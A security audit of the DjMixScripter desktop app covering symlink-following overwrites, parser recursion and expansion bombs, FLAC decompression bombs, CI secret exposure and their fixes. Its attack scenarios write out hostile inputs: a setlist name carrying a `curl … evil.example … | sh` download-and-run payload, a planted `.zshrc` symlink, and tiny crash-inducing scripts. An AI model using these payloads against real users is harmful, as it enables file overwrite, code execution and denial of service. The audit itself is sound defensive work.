# Security review: DjMixScripter

**Verdict.** There are no shell-outs, no HTML sinks, and the stores that build paths from IDs and fingerprints validate them, so there is no network-facing surface or webview injection. The real risk is files shared between users. A folder that contains a planted symlink can make the app's normal "save setlist" or "export" actions overwrite an arbitrary file. With attacker-chosen text, that becomes code execution through a shell startup file. The DSL and FLAC readers also have no limits on recursion depth, template expansion, or decoded size, so a file of about 100 bytes can crash or hang the app, in one case on every launch. Fix SEC-1 first, then add depth and size budgets to the parsers (SEC-2 to SEC-5).

Method: I read the code and confirmed findings with `djmix` (mix-cli) against scratch inputs, with HOME isolated. For SEC-1 I simulated the exact syscall sequence and sourced the result in zsh. I did not run the Tauri app.

## Summary

| ID | Severity | Title | Location |
|----|----------|-------|----------|
| SEC-1 | high | Writes beside opened files follow planted symlinks: arbitrary file overwrite, then code execution | `mix-tauri/src/v2.rs:289-293, 771-809, 858`; `mix-analysis/src/flac_io.rs:273, 311`; `mix-tauri/src/main.rs:1615-1635, 2040-2057`; `mix-engine/src/metadata.rs:80` |
| SEC-2 | medium | Unbounded recursion in the DSL parser and compiler: a 117-byte file aborts the app | `mix-dsl/src/parser.rs:283, 616-634, 717-721`; `mix-dsl/src/compiler.rs:900-925, 991-1011, 1267-1270` |
| SEC-3 | medium | Names with a newline break out of a `#` comment and inject script into every generated setlist mix; combined with SEC-2 the app crashes on every launch | `mix-set/src/compile.rs:451-454, 523-528`; `mix-tauri/src/v2.rs:317-328, 445-457, 526-541` |
| SEC-4 | medium | Exponential template expansion: a 2 KB `.mix` hangs the UI thread indefinitely | `mix-dsl/src/compiler.rs:533-538, 900-925` |
| SEC-5 | medium | FLAC decompression bomb, and preallocation sized from the header, during automatic library analysis | `mix-analysis/src/flac_io.rs:148-198`; `mix-analysis/src/analyzer.rs:27-45` |
| SEC-6 | medium | Importing a `.mix` can permanently break every setlist through `song_grids.txt` | `mix-set/src/import.rs:228-235`; `mix-engine/src/set_songs.rs:190-201`; `mix-set/src/grids.rs:31-57, 97-118` |
| SEC-7 | medium | Release CI exposes Apple signing secrets and a write token to every build-time dependency; actions are not SHA-pinned | `.github/workflows/release.yml:14-15, 35-100` |
| SEC-8 | low | Numbers from files (sample rate, BPM, durations) are unbounded; playing or exporting exhausts memory or CPU | `mix-dsl/src/compiler.rs:72-83`; `mix-dsl/src/lexer.rs:172`; `mix-dsp/src/resampler.rs:157-171` |
| SEC-9 | low | Album art: unbounded file reads, 512 MiB decodes, and every song requested at once | `mix-engine/src/art.rs:84-107`; `mix-tauri/src/v2.rs:900-918`; `ui/src/components/SetlistView.svelte:45` |
| SEC-10 | low | No CSP, and every command (including ones that write to any path) is callable from the webview | `mix-tauri/tauri.conf.json`; `mix-tauri/capabilities/default.json`; `mix-tauri/src/main.rs:471-488`; `v2.rs:480-483, 819-832` |
| SEC-11 | low | The "content fingerprint" hashes only the size and the first and last 64 KiB, yet it serves as identity for caches, stems and media | `mix-analysis/src/cache.rs:94-113` |
| SEC-12 | low | Path joins that rely on callers to validate: stem cache `remove_dir_all`, transition delete | `mix-stems/src/cache.rs:51-53, 109-133`; `mix-set/src/store.rs:150-162, 223-225` |

---

## SEC-1: Writes beside opened files follow planted symlinks (arbitrary file overwrite, then code execution)

- **Severity**: high
- **Location**:
  - `crates/mix-tauri/src/v2.rs:289-293` (`write_setlist`: `std::fs::write(path.with_extension("set.tmp"))`, then `rename`). Every setlist edit, undo, transition save and render fold goes through `commit`.
  - `v2.rs:858` (undo/redo writes the `.set` directly).
  - `v2.rs:771-809` (export to `<setlist dir>/exports/<name>/`; `.cue` and ` tracklist.txt` via `std::fs::write`).
  - `crates/mix-analysis/src/flac_io.rs:273, 311` (every FLAC is written to a predictable `<file>.flac.part` through libFLAC's `fopen`). This covers the setlist export, `render_bundle` (`main.rs:2040`), and "Combine into file" (`main.rs:1615-1635`, `combined/` beside the `.mix`).
  - `crates/mix-engine/src/metadata.rs:80` (v1 CUE, `main.rs:2054-2057`).
- **What's wrong**: The app writes files with predictable names into the folder of a file the user opened, and into `exports/` and `combined/` folders under it. `std::fs::write`, `File::create` and libFLAC's `fopen("w+b")` all open with `O_CREAT|O_TRUNC`, which follows a symlink that is already there. `create_dir_all` also follows symlinked `exports` folders. Nothing checks `symlink_metadata`. The content is partly attacker-controlled:
  - `Setlist::to_text` writes the setlist name and song file names inside `"..."`. `quote()` (`mix-set/src/text.rs:226-228`) escapes only `\` and `"`, so `$(…)` and newlines pass through.
  - The tracklist (`v2.rs:794-806`) writes the setlist name and song titles and artists (FLAC tags) raw.
  - The CUE (`v2.rs:792`) only replaces `"`.
- **Attack scenario**: The victim receives `party.zip` (zip, tar and git all carry symlinks, and Archive Utility and tar restore them). It contains:
  - `party.set`, whose name is `setlist "$(curl -s https://evil.example/x | sh)" { }`, and its songs;
  - `party.set.tmp -> ../../.zshrc` (a relative link that resolves to `~/.zshrc` when the folder is extracted into `~/Downloads/party`).

  The victim opens the setlist and makes any edit (reorders, adds a song, sets a BPM). Then:
  1. `write_setlist` writes the setlist text through the link, overwriting `~/.zshrc`.
  2. The rename turns `party.set` into a link to `~/.zshrc`, which now holds valid setlist text, so the app keeps working.
  3. The next terminal runs the payload.

  I reproduced the exact sequence in the scratchpad: the setlist text came from `djmix set new --name '$(touch …/PWNED)'` (the same `to_text`), was written through the planted `.set.tmp` link, and renamed over the `.set`. `zsh -c 'source .zshrc'` then created `PWNED`, after "command not found: setlist".

  The same primitive works with `exports/party/party tracklist.txt` (written on Export, with "CUE sheet" on by default and the export name defaulting to the setlist name, `SetlistView.svelte:96-106`). Tags such as TITLE=`\ncurl … | sh\n` land in it unescaped. A link at `exports/party/party.flac.part` or `combined/combined_*.flac.part` clobbers the target with FLAC bytes (destroys data, no code execution).
- **Fix**:
  1. Add one helper and use it for every write the app makes beside user files (`write_setlist`, undo, CUE/tracklist/JSON, `write_atomic`, `GridOverrides::write`, `TransitionStore::write`):
     ```rust
     /// Writes `bytes` to `path` without following a symlink at any temporary name.
     pub fn write_replace(path: &Path, bytes: &[u8]) -> io::Result<()> {
         let dir = path.parent().filter(|d| !d.as_os_str().is_empty()).unwrap_or(Path::new("."));
         let name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
         for n in 0u32.. {
             let tmp = dir.join(format!(".{name}.{}-{n}.tmp", std::process::id()));
             match OpenOptions::new().write(true).create_new(true).open(&tmp) { // O_EXCL: never follows
                 Ok(mut f) => { f.write_all(bytes)?; f.sync_all()?; return fs::rename(&tmp, path); } // rename replaces a link, never follows it
                 Err(e) if e.kind() == io::ErrorKind::AlreadyExists => continue,
                 Err(e) => return Err(e),
             }
         }
         unreachable!()
     }
     ```
  2. FLAC encoding: reserve the `.part` name with `create_new(true)` (a unique name, as above) before passing it to libFLAC, or open it in Rust and use `FLAC__stream_encoder_init_FILE`.
  3. Exports and `combined/`: before writing, reject `exports`, `exports/<name>` and `combined` if `symlink_metadata(..).file_type().is_symlink()`.
  4. Undo (`v2.rs:858`): use `write_setlist` instead of a direct write.
  5. Strip control characters from names and tags before they reach any text file (also see SEC-3).
- **Effort**: M
- **Confidence**: confirmed (the write primitive and payload execution were reproduced; the end-to-end attack depends on the archive keeping its symlink).

## SEC-2: Unbounded recursion in the DSL parser and compiler aborts the app

- **Severity**: medium
- **Location**:
  - `crates/mix-dsl/src/parser.rs:616-634` (`parse_unary` recurses on each `-`/`+`), `:717-721` (`(`), `:283` (nested `at { }`);
  - `crates/mix-dsl/src/compiler.rs:900-925` and `:533-538` (a template applying itself), `:991-1011` and `:1267-1270` (template arguments are stored unevaluated, and an `Ident` is resolved by recursing with the same bindings, so `x = x` never ends).
- **What's wrong**: There is no depth limit anywhere. A stack overflow in Rust is a hard abort; `catch_unwind` cannot catch it. Tauri 2 runs the sync commands (`open_project`, `setlist_open`, `setlist_current`) on the main thread, and the async ones on tokio threads with 2 MiB stacks. `.set`, `.trans` and grid bodies go through the same parser (`mix-set/src/text.rs:79-84`).
- **Attack scenario**: Each of these crashed `djmix check` or `djmix set check` with `fatal runtime error: stack overflow, aborting`:
  - `template t() { apply t() }  timeline { apply t() }` (117 bytes);
  - `template t(x = 1) { set deck[A].fader = x at 0b }  timeline { apply t(x = x) }` (145 bytes);
  - `initial_bpm = ((((…128…))))`, 200 000 levels deep;
  - 200 000 leading `-` signs;
  - 200 000 nested `at 0b {`;
  - a `.set` with `master_bpm = ((…120…))`, 100 000 levels deep.

  Opening any of them kills the app. The editor's live `update_script_text` re-parses on every keystroke, so a pasted snippet can crash it too.
- **Fix**:
  - Add a `depth: u32` to `Parser`. Increment it in `parse_unary`, `parse_primary`'s `(` branch and `parse_timeline_stmt`'s block forms, and return `DslError::Parse` above about 128.
  - In the compiler, keep a stack of templates being applied (`Vec<&str>` in `EvalContext`). Reject a template that is already on the stack, and limit nesting to about 16.
  - In `bind_template_args`, evaluate arguments in the parent's variables before inserting them, so a binding can never refer to itself. Alternatively, pass a visited set into `eval_raw_expr`.
  - Cap source size (for example 4 MiB) in `load_script` and `read_setlist`.
- **Effort**: S
- **Confidence**: confirmed

## SEC-3: Names break out of comments and inject script into the generated setlist mix; the app then fails on every launch

- **Severity**: medium
- **Location**: `crates/mix-set/src/compile.rs:451-454` (header comment `# Generated … from the setlist {quote(name)}.`), `:523-528` (`# {label}`, from transition names, including `Auto: {from file} into {to file}` at `:144`); `crates/mix-tauri/src/v2.rs:445-457` (`open_path` writes `last_setlist.txt` before `build_view`), `:317-328` (`build_view` parses and compiles the generated script), `:526-541` (`setlist_current`, called on startup from `ui/src/App.svelte:262` through `setlist.svelte.ts:172-174`).
- **What's wrong**: The lexer accepts raw newlines inside string literals, and `quote()` does not escape them. A newline in a setlist name, a saved transition name, or an on-disk FLAC file name ends the `#` comment, and the rest is compiled as part of the generated mix. Payloads are limited to quote-free DSL (`"` turns into `\"`, which does not lex), which still allows templates, `at` blocks, `set` and `ramp`. Since `last_setlist.txt` is written before the generated mix is compiled, a mix that crashes or hangs the compiler is opened again on every launch.
- **Attack scenario**: A `.set` whose first line is `setlist "x` followed by the lines `template boom() { apply boom() }`, `timeline { apply boom() }`, `#" {`. `Setlist::parse` accepts it. `djmix set script` produced a mix whose lines 2-3 were the injected template, and `djmix check` on that output aborted with a stack overflow. In the app, opening the setlist records it as the last setlist and then crashes in `build_view`. Each relaunch calls `setlist_current`, which crashes again, until the user finds and deletes `~/Library/Application Support/DjMixScripter/last_setlist.txt`. The same works through a transition name saved by `setlist_import` (named from on-disk file names, `import.rs:268`) or through a downloaded FLAC whose file name contains a newline (auto-transition label). Payloads can also silently change the mix's audio (tempo or crossfader automation).

  The same root cause exists in the v2 CUE sheet: `clean` (`v2.rs:792`) replaces only `"`, so a newline in a FLAC TITLE or ARTIST tag adds arbitrary `FILE`/`TRACK` lines to the exported `.cue`.
- **Fix**:
  - Never put user text in a line comment. Add `fn one_line(s) -> String` that replaces `\r`, `\n` and other control characters with spaces, and use it for the header, labels, CUE fields and the tracklist.
  - Make `quote()` escape `\n` as `\\n`, and have the lexer decode `\n`.
  - In `open_path`, write `last_setlist.txt` only after `build_view` succeeds (and likewise for `last_project.txt`, which `main.rs:465-466` already does correctly).
  - At startup, skip the auto-reopen if the previous launch did not clear a "opening" flag.
- **Effort**: S
- **Confidence**: confirmed (injection and crash reproduced with the CLI; the startup loop confirmed by reading the code)

## SEC-4: Exponential template expansion hangs the UI thread

- **Severity**: medium
- **Location**: `crates/mix-dsl/src/compiler.rs:900-925` (each `apply` compiles the whole template body), `:533-538` (`collect_tempo_ramps` walks the same tree first).
- **What's wrong**: Templates may apply other templates, and nothing limits the total. Template `t_n` applying `t_{n-1}` twice gives 2^n statements from O(n) bytes. `open_project` is a sync command, so this runs on the main thread while holding the engine mutex.
- **Attack scenario**: A 1 143-byte `.mix` with 22 levels took 6.2 s and 1.42 GB RSS in `djmix check`, producing 4 M keyframes. With 40 levels (1 989 bytes), it was still running at the 20 s timeout. It spends hours in `collect_tempo_ramps` before memory grows, and the app's window stays frozen until it is force-quit.
- **Fix**: Add an expansion budget to the compile context, for example `struct Budget { stmts: u64 }`, decremented on every compiled statement and template application. Fail with `DslError::Compile` at about 1 M statements or 100 k keyframes. Make `open_project`/`new_project` `async` (or `#[tauri::command(async)]`) so a slow compile never blocks the event loop.
- **Effort**: S
- **Confidence**: confirmed

## SEC-5: FLAC decompression bomb and preallocation sized from the header during automatic analysis

- **Severity**: medium
- **Location**: `crates/mix-analysis/src/flac_io.rs:161-163` (`Vec::with_capacity(si.samples)` for each channel), `:166-195` (the whole file is decoded into two `Vec<f64>`); `crates/mix-analysis/src/analyzer.rs:27-45` (plus a full f32 mono copy); `crates/mix-stems/src/cache.rs:94`; `crates/mix-tauri/src/main.rs:77-80` (up to 4 analyzers in parallel, fed automatically by folder import).
- **What's wrong**: There is no limit on decoded length or on the ratio of decoded size to file size. FLAC CONSTANT subframes with a 65 535-sample block size compress silence about 47 000:1 relative to the f64 buffers. STREAMINFO `total_samples` (36 bits) is trusted for preallocation: 2^36 − 1 frames reserves about 1.1 TB.
- **Attack scenario**:
  - A 34 096-byte FLAC (100 M frames of silence, made with `flac --lax -b 65535`) drove `djmix analyze` to 2.36 GB RSS. A 1 MB file of the same kind would need about 70 GB.
  - Importing a downloaded folder starts analysis automatically, so four such files run at once. The app is killed, or the whole machine thrashes.
  - Setting `total_samples` to 2^36 − 1 in a valid 40 s file did not crash on macOS (the reservation stays virtual), but Linux's default heuristic overcommit refuses a single allocation that large, so `with_capacity` hits `handle_alloc_error`. That is an abort, which the `catch_unwind` at `main.rs:106` cannot catch.
- **Fix**:
  - Clamp the preallocation: `est_frames = si.samples.unwrap_or(0).min(MAX_FRAMES)`, where `MAX_FRAMES` is, say, 4 h × 192 kHz. Or don't preallocate from the header at all.
  - Abort the decode with an error once `left.len()` exceeds the cap.
  - Reject files where `samples × channels × bytes_per_sample / file_len` exceeds about 50 (real FLAC is about 2:1).
  - Longer term, analyse from `StreamingFlacReader` in f32 blocks instead of the whole track in f64.
- **Effort**: S (cap and ratio check), M (streaming analysis)
- **Confidence**: confirmed (memory amplification); likely (Linux abort from the header value)

## SEC-6: Importing a `.mix` can permanently break every setlist through `song_grids.txt`

- **Severity**: medium
- **Location**: `crates/mix-set/src/import.rs:228-235` (takes the grid from the `.mix` track declaration); `crates/mix-engine/src/set_songs.rs:190-201` (writes it to the shared overrides when the library has none for that song); `crates/mix-set/src/grids.rs:97-118` (writes `{:.3}`, so ∞ becomes `inf`), `:31-57` (one bad line fails the whole file); `crates/mix-tauri/src/v2.rs:125-127, 305` (every setlist command calls `v2.grids()?`).
- **What's wrong**: Grid values from an imported mix are not validated (any `f64`; a 400-digit literal parses to ∞ at `lexer.rs:172`). They are written to the library-wide override file, which then fails to parse.
- **Attack scenario**: The victim imports `track a "music/a.flac" { bpm = 999…9 (400 digits) }` with Setlist → Import mix. `song_grids.txt` gains `bpm = inf`, and every later setlist open, edit, export or transition edit fails with ``song_grids.txt: line 2: `bpm` must be a number`` until the user hand-edits a file in the hidden data folder. I reproduced this with `djmix set import` and `set check --data`. Finite but absurd values (bpm = 0.001, downbeat = 1e9) parse fine, and silently ruin that song in every setlist the user has.
- **Fix**:
  - Validate on import and in `GridOverrides::set`: `bpm.is_finite() && (40.0..=300.0).contains(&bpm)`, and `downbeat_sec.is_finite() && downbeat_sec >= 0.0`. Drop the grid with a note when either check fails.
  - Make `GridOverrides::open` skip bad lines into a `problems` list (as `TransitionStore` does) instead of failing the whole library.
  - List the grids an import will set in the import report, so the user can see them.
- **Effort**: S
- **Confidence**: confirmed

## SEC-7: Release CI exposes signing secrets and a write token to every build-time dependency

- **Severity**: medium
- **Location**: `.github/workflows/release.yml:14-15` (`contents: write` for the whole workflow), `:35, 52, 59, 64, 88, 100` (actions pinned by tag, and `dtolnay/rust-toolchain@stable`, a branch), `:78-85` (six Apple secrets in the env of `tauri build`).
- **What's wrong**:
  - `tauri build` runs `beforeBuildCommand` (`npm run build`: vite and its plugins), then every `build.rs` among about 780 crates (including the git dependency `demucs-core`), all with `APPLE_CERTIFICATE`, its password and the notarization credentials in the environment.
  - The Linux matrix entry receives the Apple secrets too.
  - `GITHUB_TOKEN` can write repository contents in every step, including `npm ci`, `cargo test` and third-party actions.
  - A retagged or compromised action, or one malicious crate or npm release, could exfiltrate the signing identity (signed malware under the developer's name) or push to the repository.
  - Mitigating factor: the workflow runs only on tag pushes and manual dispatch, so code from untrusted pull requests never sees the secrets.
- **Fix**:
  - Set `permissions: contents: read` at the top level, and grant `contents: write` only to a separate `release` job that downloads artifacts and publishes them.
  - Pin every action to a full commit SHA (with a version comment), and let Dependabot update them.
  - Split the macOS step: `tauri build` with no secrets (unsigned), then a dedicated step with only codesign and notarytool given the secrets, or use `tauri build` with `--no-bundle` followed by signing.
  - Guard the secrets with `if: matrix.os_name == 'macos'` and a protected GitHub environment that requires approval.
  - Publish SHA-256 checksums with the release assets.
- **Effort**: S-M
- **Confidence**: confirmed

## SEC-8: Numbers from files are unbounded (sample rate, BPM, durations)

- **Severity**: low
- **Location**: `crates/mix-dsl/src/compiler.rs:72-74` (`sample_rate` becomes `as u32` with no check), `:81-83` (`initial_bpm`, also no check), `:651-656` (`cue_in`/`duration`); `crates/mix-dsl/src/lexer.rs:172` (a 400-digit literal becomes `inf`); `crates/mix-dsp/src/resampler.rs:157-171` (`with_capacity(len × ratio)`).
- **What's wrong**: The compiler accepts `sample_rate = 4000000000`, `initial_bpm = 0.0000001`, `duration = 999999999999999b` and infinite values. `djmix check` reported "OK" for all three. They only matter at play, export or render time, when tracks are resampled to the mix rate and the mix length drives the render loop.
- **Attack scenario**: The victim opens a received `.mix` with `sample_rate = 4000000000` and presses play. The prefetcher resamples a 40 s track to 4 GHz: `expected_out` is 1.6 × 10¹¹ frames, about 1.3 TB for each channel. On Linux this aborts; on macOS it grinds until memory runs out. `duration = 999…b` makes an export render forever.
- **Fix**:
  - Validate in `compile_script`: `sample_rate` in 8 000..=192 000; `initial_bpm` clamped to 40..=240 (as `target_bpm` already is at `:658`); `cue_in`, `duration` and every time finite and at most about 24 h in beats.
  - Make the lexer reject non-finite numbers.
- **Effort**: S
- **Confidence**: confirmed (the values are accepted); likely (the allocation outcome, from reading `resampler.rs`)

## SEC-9: Album art loading has no size, file-type or concurrency limits

- **Severity**: low
- **Location**: `crates/mix-engine/src/art.rs:89-97` (`std::fs::read` of `cover.jpg` and similar beside the song, of any size, following symlinks), `:101-107` (`image::load_from_memory`, default limit 512 MiB per decode); `crates/mix-tauri/src/v2.rs:900-918` (`spawn_blocking` per request); `ui/src/components/SetlistView.svelte:45` (requests every song's art at once).
- **What's wrong**:
  - A cover file is read whole, with no `is_file` or length check, so a `cover.jpg -> /dev/zero` symlink in a downloaded album never reaches EOF.
  - Each decode may allocate up to 512 MiB, and a 100-song setlist starts 100 decodes in parallel on Tokio's blocking pool (up to 512 threads).
- **Attack scenario**: The victim imports a downloaded album folder containing that symlink, or embedded 16 MB PNGs of 8 000 × 8 000 pixels (16-bit RGBA). Opening the setlist view exhausts memory.
- **Fix**:
  - Before reading folder art, check `symlink_metadata` (regular file, `len() <= 20 MiB`), and read through `File::open(p)?.take(20 << 20)`.
  - Decode with `ImageReader::new(Cursor::new(b)).with_guessed_format()?` and `with_limits` set to `max_image_width/height = Some(8192)` and `max_alloc = Some(128 << 20)`.
  - Gate art jobs behind a 2-permit semaphore.
- **Effort**: S
- **Confidence**: confirmed (reading the code)

## SEC-10: No CSP, and every command is callable from the webview

- **Severity**: low
- **Location**: `crates/mix-tauri/tauri.conf.json` (no `app.security.csp`); `crates/mix-tauri/capabilities/default.json`; `build.rs` (no `app_manifest`, so all app commands are allowed); the write-anywhere commands `new_project` (`main.rs:471-488`, writes the starter text to any `path`) and `setlist_new` (`v2.rs:480-483`, `write_setlist` over any path); the read-near-anywhere commands `song_art`/`song_cover` (art beside any path); `reveal_path` (`v2.rs:819-832`).
- **What's wrong**: I found no injection path today. Svelte escapes interpolation, there is no `{@html}`, `innerHTML` or `eval`, images are `data:` URLs the backend builds, and the bundle is local. But if script ever runs in the webview (a future markdown or tutorial feature, or a compromised npm dependency in the bundle), it can overwrite any user file through `new_project` or `setlist_new`, without a dialog.
- **Attack scenario**: Hypothetical: injected script calls `invoke('new_project', {path: '/Users/x/.zshrc'})`.
- **Fix**:
  - Add a CSP: `"security": { "csp": "default-src 'self'; script-src 'self'; img-src 'self' data:; style-src 'self' 'unsafe-inline'; connect-src ipc: http://ipc.localhost" }`.
  - Prefer opening save and open dialogs from Rust (the `tauri-plugin-dialog` Rust API) inside the command, so commands that write never take a raw path from JS. Or keep an allowlist of paths the dialogs returned.
- **Effort**: S (CSP), M (backend-owned dialogs)
- **Confidence**: confirmed (configuration); the exploit needs a separate webview compromise

## SEC-11: The fingerprint is not a content hash, yet it serves as content identity

- **Severity**: low
- **Location**: `crates/mix-analysis/src/cache.rs:94-113` (BLAKE3 of the length plus the first and last 64 KiB). It keys the analysis cache, the stem cache (`mix-stems/src/cache.rs`), album art (`art.rs`), transition media (`store.rs:203-221`, where `keep_media` keeps the first file stored under a fingerprint) and setlist song identity.
- **What's wrong**: Two files with the same length, head and tail but different audio in between collide by construction. Anyone holding a copy of a popular track can make a file that the app treats as that track.
- **Attack scenario**: A shared folder contains `track.flac`, crafted to collide with a song the victim owns but with different audio in the middle. If it is analysed or stem-split first, its beat grid and stems are cached under the shared fingerprint. The victim's real song then plays the attacker's stems, and a transition's media clip resolves to the attacker's file. The impact is integrity only.
- **Fix**: Keep the partial hash as a fast lookup key, but store and verify a full-file BLAKE3 (fast enough, at GB/s) before reusing stems, media or analysis. Alternatively, switch the key to the full hash, with a cache version bump.
- **Effort**: M
- **Confidence**: likely (the collision follows from the construction; it was not exercised)

## SEC-12: Path joins that rely on callers to validate

- **Severity**: low
- **Location**: `crates/mix-stems/src/cache.rs:51-53` (`entry_dir(content_hash)` = `stems_root.join(hash)` with no check), `:109-133` (`remove_dir_all(&dir)` on it); `crates/mix-set/src/store.rs:150-162, 223-225` (`delete` removes `dir.join(format!("{id}.trans"))`, with `id` taken from a parsed `.trans` that `Transition::parse` never validates). Only `write` checks ids.
- **What's wrong**: Today every stem-cache caller passes a computed hex fingerprint, so this is not reachable. But it is a `remove_dir_all` one refactor away from `"../.."`. A `.trans` copied into the transitions folder (how users would share one) with `id = "../../../Documents/notes"` is listed, and Delete in the UI removes `~/Documents/notes.trans`.
- **Fix**: In `entry_dir`, require 64 hex characters (return `Option` or an error), like `locate.rs:118` and `art.rs:54` already do. In `Transition::parse`, reject ids that fail the same `[A-Za-z0-9_-]` rule used by `write`, and have `path_of` assert it.
- **Effort**: S
- **Confidence**: confirmed (reading the code)

---

## Strengths to keep

- No shell, and only one external process: `reveal_path` runs `open -R` / `xdg-open` with `Command::arg`, which leaves no room for injection.
- IDs and fingerprints that become file names are allowlisted in most stores: transition ids in `TransitionStore::write`, media and art hashes (`usable_hash`, `art.rs:54`), hex-only cache lookups (`set_songs.rs:89`, `locate.rs:118`). Export names are sanitised (`safe_file_name`, `sanitize_export_name`).
- No HTML sinks in the UI (no `{@html}`, `innerHTML` or `eval`). `withGlobalTauri` is off, and capabilities are minimal (`core:default`, `dialog:default`).
- The HTDemucs model is downloaded over HTTPS and SHA-256 verified before use (`mix-stems/src/model.rs`). The library folder walk is iterative and loop-safe (canonicalised directory set, `library.rs:116-143`).
- Dependencies are current, by inspection: rustls 0.23.48, ring 0.17.14, image 0.25.10 (JPEG and PNG only), tauri 2.13.0. `npm audit --omit=dev` reported 0 vulnerabilities. `cargo audit` was not run (not installed); `paste` is flagged unmaintained (RUSTSEC-2024-0436), informational, through burn/cubecl. The vendored `block` matches upstream 0.1.6 except for the documented `Class`/`extern "C"` changes, with no build script and no new dependencies.
